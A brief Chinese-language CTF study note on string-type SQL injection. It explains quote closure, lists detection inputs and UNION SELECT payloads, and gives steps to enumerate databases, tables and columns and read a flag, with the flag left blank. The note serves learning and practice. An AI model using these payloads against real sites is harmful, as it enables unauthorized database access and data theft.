# 字符型注入

- **原理**：参数被引号包裹进字符串型查询，如 `SELECT * FROM users WHERE name='$name'`，需闭合引号再注入。
- **判断方法**：输入 `admin'`、`admin' and '1'='1`、`admin' and '1'='2` 对比页面；注意单 / 双引号类型。
- **典型 payload**：
  - 闭合判断：`admin'--+`
  - 联合查询：`-1' union select 1,2,3--+`
  - 查当前库：`-1' union select database(),2,3--+`
- **步骤**：
  1. 加引号判断报错与闭合方式；
  2. 注释掉后续引号与语句，`order by` 定列数；
  3. 联合查询定位回显位，逐层爆库、表、列；
  4. 读取 flag 字段内容。
- **Flag**：`________`
